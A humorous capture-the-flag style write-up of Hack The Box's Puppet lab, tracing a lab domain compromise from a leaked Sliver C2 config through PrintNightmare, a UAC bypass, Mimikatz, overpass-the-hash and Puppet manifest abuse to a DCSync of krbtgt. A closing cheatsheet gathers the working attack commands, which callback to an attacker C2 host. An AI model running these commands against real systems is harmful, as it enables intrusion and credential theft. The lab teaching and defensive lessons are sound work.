---
title: "Puppet — HTB Mini Pro Lab Writeup (I moved into a stranger's C2 and took the whole domain)"
date: 2025-10-30
updated: 2026-10-11
summary: "A full HTB Puppet writeup (Hack The Box Mini Pro Lab), recon to krbtgt. Anonymous FTP leaks a stranger's Sliver C2 operator config, so I rewrite one line and inherit their C2. Then PrintNightmare to admin, a BOF UAC bypass to SYSTEM, overpass-the-hash onto the DC, then the Puppet master runs my payload on the DC."
platform: HTB Mini Pro Labs
category: misc
difficulty: hard
cve: [CVE-2021-34527]
tags: [active-directory, sliver, c2, printnightmare, uac-bypass, pass-the-hash, kerberos, puppet, dcsync, lateral-movement]
chain:
  - { phase: 'Recon', label: 'Anonymous FTP leaks a stranger''s Sliver operator config' }
  - { phase: 'Initial Access', label: 'Rewrite one lhost line and inherit their live C2 sessions' }
  - { phase: 'Privilege Escalation', label: 'PrintNightmare (CVE-2021-34527) mints a local admin on FILE01' }
  - { phase: 'UAC Bypass', label: 'UAC-BOF-Bonanza lifts the token to NT AUTHORITY\SYSTEM' }
  - { phase: 'Credential Access', label: 'Mimikatz dumps the Tier-1 svc_puppet_win_t1 NTLM hash' }
  - { phase: 'Lateral Movement', label: 'Overpass-the-hash to DC01, crack an SSH key, sudo puppet to root' }
  - { phase: 'Domain Dominance', label: 'A node manifest makes the DC run my payload; DCSync krbtgt' }
---

> [!NOTE]
> **The premise:** an internal red-team engagement against the `puppet.vl` network. The brief says there's "an existing C2 foothold" somewhere. What the brief politely omits is that the foothold is *someone else's* C2, and they left the keys to it on an FTP server that any passing stranger can read. Reader, I was that passing stranger, and I have no regrets.

This is a full **HTB Puppet writeup** — Hack The Box's **Puppet** Mini Pro Lab, start to finish, no steps skipped and no dignity preserved. Three hosts, one Active Directory domain, and a configuration-management server that will happily run anything you ask it to on the Domain Controller as long as you ask nicely in YAML. It is, genuinely, one of the most *fun* chains I've done all year, because the opening move is less "hack" and more "walk through an unlocked door wearing the owner's jacket while they wave at you."

HTB handed me a certificate at the end of this one with the name **"Syed Sheeban"** on it, which is close enough to mine that I'm framing it. Across the box I got to touch every food group of offensive security — enumeration, Active Directory attacks, DevOps-infrastructure exploitation, local privilege escalation, lateral movement, and C2 operations — which is a fancy way of saying I got to do all my favourite crimes in one sitting.

What follows is the detailed version: every host, every tool, real screenshots at each stage, and a running commentary from a man slowly realising the hardest part of this box was going to be *resisting* the Golden Ticket at the end. I've put the "why does this even work" explanations inline, because a walkthrough that just lists commands is a recipe, and I promised you a story. If you only want the commands, there's a copy-paste cheatsheet in the collapsible at the very bottom — go, be free.

> [!TIP]
> **The whole chain in one breath:** anonymous FTP → steal a Sliver C2 operator config → rewrite one line (`lhost`) → connect to the *enemy's* C2 → ride a beacon onto **FILE01** → PrintNightmare → local admin → BOF UAC bypass → **SYSTEM** → Mimikatz a Tier-1 admin's hash → overpass-the-hash onto **DC01** → loot an SSH key → crack its passphrase (it's `puppet`, I'm begging you to believe me) → `sudo puppet apply` for instant root on the C2 box → abuse the **Puppet master** to push a payload to **DC01** as SYSTEM → DCSync → `krbtgt`.

---

## Act 0 — The lay of the land (or: who are these three sad machines)

There are three hosts in this domain, and the lab only lets you see one of them at the start, because it believes in character growth:

| Host | IP | What it secretly is |
|------|-----|---------------------|
| `PUPPET-PM01` | `10.13.38.33` | Linux jump box. Also the Puppet master. Also the **C2 server**. Overachiever. |
| `PUPPET-FILE01` | `172.16.40.50` | Windows file server, hiding on the internal network. |
| `PUPPET-DC01` | `172.16.40.5` | The Domain Controller. The prize. |

Only `PM01` is reachable at the start. `FILE01` and `DC01` live on the `172.16.40.0/24` internal segment, which is the lab's gentle way of telling you that you *will* be pivoting, and you *will* be pretending you understand routing.

Rustscan first — because I enjoy watching ports appear faster than my patience can decay — and then a proper Nmap on whatever it finds, because rustscan is the hype man and Nmap is the one who actually does the interview:

```bash
rustscan --addresses 10.13.38.33 -- -A -T5 -oN scan
```

```text
PORT      STATE SERVICE        VERSION
21/tcp    open  ftp            vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|  -rw----r--  1 0  0      2119 Oct 11 2024 red_127.0.0.1.cfg
|_ -rwxr-xr-x  1 0  0  36515304 Oct 12 2024 sliver-client_linux
22/tcp    open  ssh            OpenSSH 8.9p1 Ubuntu
8140/tcp  open  ssl/puppet?
8443/tcp  open  ssl/https-alt?
31337/tcp open  ssl/Elite?
| ssl-cert: Subject: commonName=multiplayer
|_          Issuer:  commonName=operators
```

Five ports, and every single one of them is a confession:

- **21** — anonymous FTP with a file *literally named* `sliver-client_linux` sitting inside it. Subtle as a car alarm.
- **22** — SSH. Boring now, extremely relevant in Act III. Foreshadowing is free.
- **8140** — the **Puppet agent** port. Burn this into your memory. It is the entire back half of the box and it is standing here in plain sight whistling innocently.
- **8443** — Puppet Server's API/CA port. More config-management breadcrumbs.
- **31337** — "Elite," naturally (hello, fellow 1998). The TLS cert's CN is `multiplayer` and the issuer is `operators`. If you have ever stood up a **Sliver** team server, those two words should make the hair on the back of your neck file a formal complaint. That is a Sliver *multiplayer* listener — the port other operators connect to — exposed to the whole internet wearing absolutely no pants.

So the attack surface doesn't need me to *find* it. It introduces itself, shakes my hand, and offers me a drink. Let's go meet the FTP server that's handing out C2 clients like it's a trade show.

---

## Act I — PM01: inheriting a stranger's command-and-control

### The single most generous FTP server in the state of Virginia

Anonymous login, `ls`, and there they are — a 36 MB Sliver client binary and a tiny `.cfg` file, sitting together like a padlock taped to its own key:

![Anonymous FTP login to 10.13.38.33 showing red_127.0.0.1.cfg and sliver-client_linux available for download](./images/puppet/01-ftp-anon-listing.png)

*Two files. One is a C2 client. The other is the credential to log into a C2 with it. I downloaded both, obviously, because I was raised right.*

> [!NOTE]
> **What is Sliver, and why do I suddenly care?** [Sliver](https://github.com/BishopFox/sliver) is an open-source command-and-control (C2) framework — think Cobalt Strike's hungry younger sibling. A **team server** runs the show; **implants** (beacons/sessions) call home to it; and **operators** connect to the team server to drive those implants. That last connection — operator → team server — happens over a **multiplayer** listener (the `31337` we just saw), and operators authenticate with a `.cfg` **operator profile**: a bundle containing their name, a CA, and an mTLS cert+key. So the file on this FTP server isn't malware config — it's a *login*. Whoever built this lab's "existing foothold" left their operator credentials on an anonymous share. This is the digital equivalent of leaving your house keys in the lock with a sticky note reading "it's me."

### One line of config stands between me and a fully stocked C2

Let's actually read the thing:

![cat of red_127.0.0.1.cfg showing the Sliver operator config: operator 'red', an mTLS token, and lhost now pointing at 10.13.38.33](./images/puppet/02-sliver-config-cat.png)

Operator `red`, a satisfyingly chunky mTLS token, and — the only field that matters — `"lhost": "127.0.0.1"`. The profile assumes you're connecting to the team server from *on the box itself*, over loopback, because that's where the real operator sat. I am not on the box. Yet. But the multiplayer listener is bound publicly (Nmap told us: `31337` is open to the world), so the fix is exactly as stupid as you're hoping: change `127.0.0.1` to `10.13.38.33` and point the profile at the box's real address.

```bash
# edit red_127.0.0.1.cfg:  "lhost": "127.0.0.1"  ->  "lhost": "10.13.38.33"
sliver-client import red_127.0.0.1.cfg
./sliver-client_linux            # connect as operator 'red'
```

![Sliver client connecting to 10.13.38.33:31337 and dropping into the sliver shell with the banner 'All hackers gain miracle'](./images/puppet/03-sliver-connected.png)

*The server banner reads "All hackers gain miracle." I did not write it, but I have never in my life felt more spiritually addressed.*

We are now a card-carrying **operator** on the target's own C2 infrastructure. Not a beacon. Not a lowly implant. An *operator* — the person who gives the orders. The difference between those two things is the difference between being a prisoner and being the warden, and it is the entire reason this box opens the way it does.

### `sessions`, or: a guided tour of everyone who's already compromised

```text
sliver > sessions
```

![Sliver sessions listing showing existing beacons already calling back to the team server, including the FILE01 host](./images/puppet/04-sliver-sessions.png)

Somebody did all the hard initial-access work, popped a box on the internal network, and then left the loot drawer unlocked. There are beacons *already* phoning home. I did not breach `FILE01`. I **adopted** it. It was already on the C2; I just showed up with the right lanyard and the beacon didn't know the difference, because to a beacon, every operator with a valid profile is Mom.

> [!TIP]
> **Allergic to editing JSON?** You can leave the profile pointed at loopback and bend the network to its expectations instead — forward your local `127.0.0.1:31337` straight to the box with `socat`, so the unmodified config "sees" loopback and never finds out it's been lied to:
> ```bash
> socat TCP-LISTEN:31337,bind=127.0.0.1,reuseaddr,fork TCP:10.13.38.33:31337
> ```
> Same destination, zero edits, slightly more smug. Choose your fighter.

Onward to `FILE01`, where we land as the user `bruce.smith` — a man whose credentials I never asked for and will never thank.

---

## Act II — FILE01: from "please print" to NT AUTHORITY\SYSTEM

### A stable session, because beacons are flaky and so, frankly, am I

The pre-existing beacon was too twitchy for real interactive work — it had the attention span of a browser tab — so I asked Sliver to spawn a fresh, stable session with `interactive`:

![Sliver spawning a new interactive session to FILE01 (172.16.40.50) as a windows/amd64 host](./images/puppet/05-file01-interactive.png)

New session, `windows/amd64`, running as `bruce.smith`. Now I can issue commands without the shell dissolving mid-sentence like a dream I'm trying to describe at breakfast.

### BloodHound, and a name you are legally required to remember

House rules for any Windows box in a domain: before you do anything clever, map the terrain. Drop SharpHound in `C:\Temp`, collect everything, pull the loot back, and feed it to BloodHound so a graph can tell you who's secretly powerful.

```powershell
cd C:\Temp
.\SharpHound.exe -c all
```

![SharpHound running on FILE01 with -c all, resolving collection methods and writing a BloodHound zip](./images/puppet/06-sharphound-run.png)

`bruce.smith` turns out to be a member of a group called **Employes** — yes, spelled like that, and no, I will not be fixing it; the typo is canon now and we honour it.

![BloodHound graph showing BRUCE.SMITH@PUPPET.VL is a member of EMPLOYEES@PUPPET.VL, boxed and annotated 'interesting group'](./images/puppet/07-bloodhound-employes.png)

Nothing in that group is *immediately* exploitable, which is BloodHound's favourite way of wasting ninety seconds of your life. But one account keeps surfacing with suspiciously juicy outgoing edges, and it tattoos itself onto my brain for later:

![BloodHound node for SVC_PUPPET_WIN_T0@PUPPET.VL, a service account that looks far too privileged for comfort](./images/puppet/08-bloodhound-svc-t0.png)

**`SVC_PUPPET_WIN_T0`.** Write it on your hand. In a Puppet-managed Windows shop, a service account with "T0" (Tier 0) in its name is basically a neon sign flashing *"I AM HOW YOU GET THE DOMAIN CONTROLLER."* We can't touch it yet — we have no creds for it and no path to it — so we file it under "ominous" and go hunting for a local privilege escalation instead.

### PrintNightmare: the vulnerability that simply refuses to retire

I ran `PrivescCheck.ps1` to enumerate the host and, crucially, to generate evidence I can actually read instead of vibes I have to defend:

```powershell
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended -Audit -Report PrivescCheck_$($env:COMPUTERNAME) -Format TXT,HTML"
```

![PrivescCheck report row rated High: the Point and Print configuration has RestrictDriverInstallationToAdministrators set to 0, so non-admins can install printer drivers](./images/puppet/09-privesccheck-spooler.png)

The **Print Spooler** service is running and vulnerable — classic **PrintNightmare (CVE-2021-34527)**. In 2025. On purpose. I am not going to stand here and argue with free SYSTEM.

> [!NOTE]
> **Why does a *printing* bug give you admin?** PrintNightmare abuses the Windows Print Spooler's `RpcAddPrinterDriverEx` call, which lets a client tell the spooler to load a driver DLL. The spooler runs as SYSTEM and — in the vulnerable configuration — fails to properly check that the "driver" is signed or that the caller should be allowed to do this. So you hand it a DLL, it loads your DLL as SYSTEM, and your DLL does something rude like "create a new local administrator." It is, in spirit, asking the most privileged service on the machine to install a printer and quietly slipping a backdoor into the ink.

`Invoke-Nightmare` (a tidy PoC implementation) does exactly that — it drops a fresh local admin account for us:

```powershell
Invoke-Nightmare -DriverName "Xerox" -NewUser "hacker.user" -NewPassword "SuperSecure123!"
```

![Invoke-Nightmare exploiting PrintNightmare to add a new local administrator account hacker.user on FILE01](./images/puppet/10-invoke-nightmare.png)

*`hacker.user` / `SuperSecure123!`. Yes, those are the real creds I used. No, I am not proud of the password. Yes, it worked on the first try, which is somehow more embarrassing.*

### A brand-new local admin who, hilariously, isn't allowed to do admin things

Here's a cruel little twist that trips up everyone exactly once. Having an admin *account* and having an admin *token* are two different kinds of sad. I generated a Sliver implant, uploaded it, and executed it as `hacker.user` via RunAs to get a session running in that user's context:

```bash
# in sliver
generate --mtls pm01.puppet.vl:8443 --os windows --arch amd64 --format exe
```
```powershell
runas /user:hacker.user /savecred "C:\Temp\INTELLIGENT_DESK.exe"
```

![Sliver landing a new session as hacker.user after a RunAs execution on FILE01](./images/puppet/11-runas-session.png)

And then the inevitable disappointment: `whoami /all` shows **Medium** integrity.

![whoami /all output on FILE01 showing Mandatory Label Medium Mandatory Level, S-1-16-8192](./images/puppet/12-medium-integrity.png)

> [!NOTE]
> **Why is my admin account stuck at "Medium"?** Blame **UAC** and **split tokens**. When an administrator logs in with UAC enabled, Windows hands them *two* tokens: a neutered "Medium integrity" one for everyday life, and a full "High integrity" one that only activates when something elevates (the "are you sure?" prompt). Our RunAs session got the filtered token — `S-1-16-8192` is literally the Medium Mandatory Level SID. So we're an administrator wearing a visitor badge. To do SYSTEM-level things, we need to get the *other* token, and we can't click a consent prompt over a C2. Enter: the UAC bypass.

### UAC-BOF-Bonanza → SYSTEM (the good token, at last)

Rather than the usual `fodhelper`/`eventvwr` registry tricks, I reached for [**UAC-BOF-Bonanza**](https://github.com/icyguider/UAC-BOF-Bonanza) — a collection of Beacon Object Files (BOFs) that implement a pile of public UAC bypasses and load cleanly as Sliver extensions. Compile the BOFs, drop them into `~/.sliver-client/extensions/`, load them, and fire `SspiUacBypass` (which, in the author's own words, "works most of the time" — and in UAC-bypass terms, "most of the time" is a five-star Yelp review):

```bash
git clone https://github.com/icyguider/UAC-BOF-Bonanza && cd UAC-BOF-Bonanza && make
cp -r * ~/.sliver-client/extensions/
# in sliver:  extensions load <path> ... then:
SspiUacBypass C:\Temp\shell.exe
```

![Sliver session list after the SspiUacBypass run: a new mTLS session from FILE01 (172.16.40.50) running as NT AUTHORITY\SYSTEM, marked ALIVE](./images/puppet/13-sspi-uac-bypass.png)


A moment later a new session checks in — and this one is wearing the grown-up badge:

![Sliver running mimikatz privilege::debug on the elevated FILE01 session, which answers Privilege '20' OK](./images/puppet/14-file01-system.png)

**`NT AUTHORITY\SYSTEM`.** FILE01 is ours, roots and branches. The visitor badge has been upgraded to a master key, and nobody at the front desk noticed.

### Mimikatz, and the Tier-1 admin we actually came here for

An elevated session means it's Mimikatz weather. With `privilege::debug` to get the right to read other processes' memory, `sekurlsa::logonpasswords` rifles through what LSASS is holding onto:

```text
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords
```

![Mimikatz output on FILE01 revealing the svc_puppet_win_t1 service account and its domain NTLM hash](./images/puppet/15-mimikatz-svc-t1.png)

There's a cached logon for **`svc_puppet_win_t1`** — domain `PUPPET`, NTLM hash sitting right there in the open like a wallet on a park bench:

```text
Username : svc_puppet_win_t1
Domain   : PUPPET
NTLM     : 784c7b51056579e64f74c71cb013dda6
```

Not the `T0` from BloodHound — this one's a Tier-**1** admin — but crucially, a user who is *allowed to log into DC01*. Our humble `bruce.smith` couldn't get near the Domain Controller; this account can. I fed the hash to hashcat for a respectful few minutes, purely out of tradition. It did not crack. That's completely fine — a hash that refuses to crack is just a hash that would prefer to be *passed* instead. We oblige in the next act.

---

## Act III — DC01: pulling the Puppet master's strings

### Overpass-the-hash onto the Domain Controller

You don't need a plaintext password to speak Kerberos — you need the account's RC4 key, and for an RC4-enabled account the NTLM hash *is* that key. So Rubeus trades the hash for a legitimate Kerberos TGT and injects it straight into our session:

```text
Rubeus.exe asktgt /user:svc_puppet_win_t1 /domain:puppet.vl /rc4:784c7b51056579e64f74c71cb013dda6 /nowrap /ptt
```

![Rubeus performing an overpass-the-hash, requesting a TGT for svc_puppet_win_t1 with the RC4 hash and injecting it](./images/puppet/16-rubeus-asktgt.png)

The before-and-after here is the whole point. *Before* the ticket, the DC's shares were a brick wall — `Access is denied` on everything, no exceptions, no appeals:

![Access denied attempting to list the 'it' share on dc01.puppet.vl before the TGT is injected](./images/puppet/17-shares-denied.png)

*After* the ticket, the exact same command strolls right in. Kerberos is a beautiful protocol for precisely one reason: once it decides you're allowed, it stops asking follow-up questions.

```powershell
dir \\dc01.puppet.vl\it\ -Force
```

![Directory listing of the 'it' share on DC01 after TGT injection, showing a .ssh folder, firewalls, Autologon64.exe and PsExec64.exe](./images/puppet/18-dc01-it-share.png)

An `it` share with a `.ssh` directory in it, on a Windows DC, holding keys for a *Linux* box. If you've been keeping track of which host in this domain runs Linux, you already know exactly where this is heading and you're already smiling.

### An SSH key whose passphrase is — and I need you to sit down for this — "puppet"

Inside `.ssh`: a private `ed25519` key and its matching `.pub`:

![Listing of the .ssh directory on DC01's share showing an ed25519 private key and ed25519.pub](./images/puppet/19-ssh-keys-found.png)

The public key's comment reads `svc_puppet_lin_t0@puppet.vl`, so this key logs into the **Linux** host (PM01 — the C2/Puppet box that's been quietly hosting this entire party) as `svc_puppet_lin_t0`. The private key is passphrase-protected, which buys the defenders roughly the length of one `rockyou` run:

```bash
ssh2john ed25519 > hash.txt
john --wordlist=rockyou.txt hash.txt
```

![ssh2john and john cracking the ed25519 key passphrase, revealing it as 'puppet'](./images/puppet/20-ssh-key-crack.png)

The passphrase is **`puppet`**. On the Puppet box. I want to be angry, but honestly, at this point I respect the commitment to a theme more than I respect most of my own life choices.

```bash
ssh -i ed25519 svc_puppet_lin_t0@puppet.vl
```

We're now a low-privilege user on PM01 — the same machine that's been serving the FTP, the C2, and the ominous foreshadowing this whole time. Full circle. The snake has found its tail and is eating it.

### `sudo -l`, and a two-word review: "easy root"

First reflex on any Linux shell, pure muscle memory at this point:

```bash
sudo -l
```

![sudo -l output for svc_puppet_lin_t1 showing (ALL) NOPASSWD: /usr/bin/puppet](./images/puppet/21-sudo-l-puppet.png)

```text
User svc_puppet_lin_t0 may run the following commands on puppet:
    (ALL) NOPASSWD: /usr/bin/puppet
```

Here's the thing about `puppet`: its entire job in life is to make a system match a desired state, which means its entire job is *running things as root*. Handing an attacker `sudo puppet` is handing them `sudo bash` with a YAML accent and extra steps. [GTFOBins](https://gtfobins.github.io/gtfobins/puppet/) documents the one-liner; a reverse shell lands in [penelope](https://github.com/brightio/penelope) as `root@puppet`:

![sudo puppet apply -e with an exec resource that runs a bash reverse shell, and penelope catching it as root@puppet](./images/puppet/22-puppet-apply-root.png)

The author's own margin note in the original report reads *"This easy root. LOL,"* and I am leaving it in forever, because editing it would be a betrayal of the moment.

### The actual finale: asking the Puppet master to pwn the DC on my behalf

This is where Puppet stops being a cute privesc footnote and becomes the entire reason the box has its name. A **Puppet master** renders configuration catalogs and ships them to its **agents**; on Windows, that agent runs as **SYSTEM**. DC01 is one of those managed agents. So I don't need to attack the Domain Controller directly — I just need to become the thing the DC already obeys, and then *tell it what to be*. It will comply, enthusiastically, because obedience is its whole personality.

Now that we're root on the master, we enumerate how it's wired — which environment, which node names, where the manifests live:

![Root on PM01: ps aux shows the puppet master process, puppet config print shows the environment, manifest and module paths, and puppet cert list shows signed certs for dc01, file01 and puppet](./images/puppet/23-puppet-master-enum.png)

Then I stage a Windows payload somewhere DC01 can actually reach it — my old FILE01 access drops `shell.exe` onto the `Files` share:

![puppet config print for the master section returning the environmentpath, the production manifests directory and the modulepath](./images/puppet/24-files-share-upload.png)

…and define a node manifest for `dc01.puppet.vl` that runs it. On its next scheduled check-in, the DC dutifully pulls the catalog, sees it's "supposed to" be running my payload, and does so — as SYSTEM. A new session blooms from `172.16.40.5`:

![Sliver session from DC01 (172.16.40.5) running as PUPPET\svc_puppet_win_t0 after the Puppet agent executed the staged payload](./images/puppet/25-dc01-session-t0.png)

And `whoami` on that session reads **`PUPPET\svc_puppet_win_t0`** — the exact account I told you to write on your hand back in Act II. The Windows Puppet agent runs as that Tier-0 service account, and that account is a member of **Administrators** on the DC. The foreshadowing has, at long last, foreshadowed. Chekhov's service account.

### DCSync, `krbtgt`, and the ticket I deliberately did not forge

Administrator on the DC means replication rights, and replication rights mean **DCSync** — the ability to politely ask the DC for any account's secrets as though you were another domain controller:

```text
mimikatz # lsadump::dcsync /domain:puppet.vl /user:krbtgt
```

![BloodHound graphs showing ADMINISTRATORS@PUPPET.VL holds DCSync and AllExtendedRights over the PUPPET.VL domain, and SVC_PUPPET_WIN_T0 reaches Administrators through ADMINS_T0](./images/puppet/26-dcsync-krbtgt.png)

That's the `krbtgt` hash — the master key to the entire Kerberos kingdom, the one that makes **Golden Tickets** possible: forged TGTs for any user, any group, valid until someone rotates the key (which, in most real shops, happens slightly less often than Halley's Comet).

And this is exactly where I stop. **I dumped `krbtgt` purely as proof of full domain compromise, and deliberately did *not* forge a Golden Ticket.** Owning the DC and pulling `krbtgt` is the demonstration; minting forged tickets is the part you only do when the scope says so in writing and someone's counter-signed it. The box is done. `puppet.vl` is mine, from an anonymous FTP banner all the way to `krbtgt`.

---

## The curtain call (or: please, for the love of logs, don't do any of this in prod)

Six things, in roughly the order they ruined `puppet.vl`:

1. **Anonymous FTP was serving a live C2 operator profile.** Kill anonymous access to internal services, and never store operator/C2 credentials on a readable share. That file was a login, not a loot drop.
2. **PrintNightmare in 2025.** Patch the Print Spooler or disable it where it isn't needed. The CVE is old enough to be in school.
3. **A flat path between a file server and the config-management master.** Landing a beacon on FILE01 should not put the Puppet master one hop away. Segment it.
4. **Secrets on shares, "protected" by a passphrase of the hostname.** Rotate keys, vault them, and use `eyaml` for Hiera secrets instead of leaving private keys lying around in `\it\.ssh`.
5. **`sudo puppet` = `sudo bash`.** Config-management binaries are root-equivalent by design. `NOPASSWD` on them is just root with a longer name.
6. **The Puppet agent runs as SYSTEM** — which is normal and unavoidable, and is *precisely why* control of the master is a domain-wide SYSTEM-RCE primitive. Lock down who can write manifests, and alert on manifest and certificate changes like your domain depends on it, because it does.

Puppet earns its name twice over: once for the software, and once for the specific feeling of watching a Domain Controller run your payload because its master told it to and it never thought to ask why. 10/10. Would inherit a stranger's C2 again.

---

## Puppet HTB — frequently asked questions

**What is the HTB Puppet lab?**
Puppet is a Hack The Box **Mini Pro Lab**: a small, multi-host Active Directory environment (here, three machines on the `puppet.vl` domain) that strings together enumeration, C2 operations, Windows privilege escalation, lateral movement, and a DevOps-infrastructure attack through Puppet configuration management — ending in full domain compromise.

**How do you get the initial foothold on Puppet?**
Through anonymous FTP on PM01, which exposes a **Sliver C2 operator config** and the Sliver client binary. You rewrite the config's `lhost` from `127.0.0.1` to the box's IP, import it, and connect to the exposed multiplayer listener on port `31337` — joining the target's own C2 as an operator, with beacons already waiting.

**Why is leaking a Sliver C2 operator config such a big deal?**
Because an operator profile is a *login*, not just settings. It contains the mTLS certificate and key an operator uses to authenticate to the team server. Anyone who holds it can connect as a trusted operator and drive every implant already calling home — no exploit required.

**Why does `sudo puppet apply` give you root?**
Because Puppet's whole purpose is enforcing system state as root. A `puppet apply` run with an `exec` resource executes that command as root, so `NOPASSWD` sudo on `/usr/bin/puppet` is effectively unrestricted root access. (See GTFOBins for the canonical one-liner.)

**How does the Puppet master let you compromise the Domain Controller?**
The master compiles configuration catalogs and ships them to its agents; the Windows agent on DC01 runs as SYSTEM. With root on the master you can author a node manifest targeting the DC's certname and have it run your payload — so the DC executes your code as SYSTEM entirely on its own, on its next check-in.

**Is it okay to publish an HTB writeup?**
Retired content and your own completed lab notes are generally fair game; active Pro/Mini-Pro Lab content can be restricted while it's live. Always check the box's current status and HTB's writeup policy before you hit publish. This write-up is built from my own completed engagement and contains no flag strings.

---

<details>
<summary><strong>The whole chain as a copy-paste cheatsheet</strong> (click to expand)</summary>

```bash
### Act I — PM01 (10.13.38.33): inherit the C2 ###########################
rustscan --addresses 10.13.38.33 -- -A -T5 -oN scan
# anon FTP -> grab red_127.0.0.1.cfg + sliver-client_linux
# edit cfg: "lhost": "127.0.0.1"  ->  "10.13.38.33"
sliver-client import red_127.0.0.1.cfg
./sliver-client_linux                 # connect as operator 'red'
# sliver> sessions                    # existing beacons are already waiting
# (alt) socat TCP-LISTEN:31337,bind=127.0.0.1,reuseaddr,fork TCP:10.13.38.33:31337

### Act II — FILE01 (172.16.40.50): -> SYSTEM ############################
# sliver> interactive                 # stable session as bruce.smith
cd C:\Temp & .\SharpHound.exe -c all  # BloodHound -> note SVC_PUPPET_WIN_T0
# PrivescCheck flags Print Spooler = PrintNightmare (CVE-2021-34527)
Invoke-Nightmare -DriverName "Xerox" -NewUser "hacker.user" -NewPassword "SuperSecure123!"
# sliver> generate --mtls pm01.puppet.vl:8443 --os windows --arch amd64 --format exe
runas /user:hacker.user /savecred "C:\Temp\INTELLIGENT_DESK.exe"   # = Medium integrity
# UAC bypass via UAC-BOF-Bonanza (SspiUacBypass) -> NT AUTHORITY\SYSTEM
# mimikatz> privilege::debug ; sekurlsa::logonpasswords
#   svc_puppet_win_t1  NTLM 784c7b51056579e64f74c71cb013dda6  (won't crack -> pass it)

### Act III — DC01 (172.16.40.5): -> krbtgt #############################
Rubeus.exe asktgt /user:svc_puppet_win_t1 /domain:puppet.vl /rc4:784c7b51056579e64f74c71cb013dda6 /nowrap /ptt
dir \\dc01.puppet.vl\it\ -Force       # .ssh + ed25519 key
ssh2john ed25519 > h.txt ; john --wordlist=rockyou.txt h.txt   # passphrase: puppet
ssh -i ed25519 svc_puppet_lin_t0@puppet.vl    # onto PM01 (Linux)
sudo -l                                # (ALL) NOPASSWD: /usr/bin/puppet  -> root (GTFOBins)

# --- abuse the Puppet master so the DC runs your payload as SYSTEM ---
puppet config print environmentpath --section master
# stage payload on \\file01.puppet.vl\Files, author a node manifest for dc01.puppet.vl,
# wait for check-in -> session on 172.16.40.5 as PUPPET\svc_puppet_win_t0 (Administrators)

# mimikatz> lsadump::dcsync /domain:puppet.vl /user:krbtgt   # proof of DA (no Golden Ticket, by choice)
```

</details>
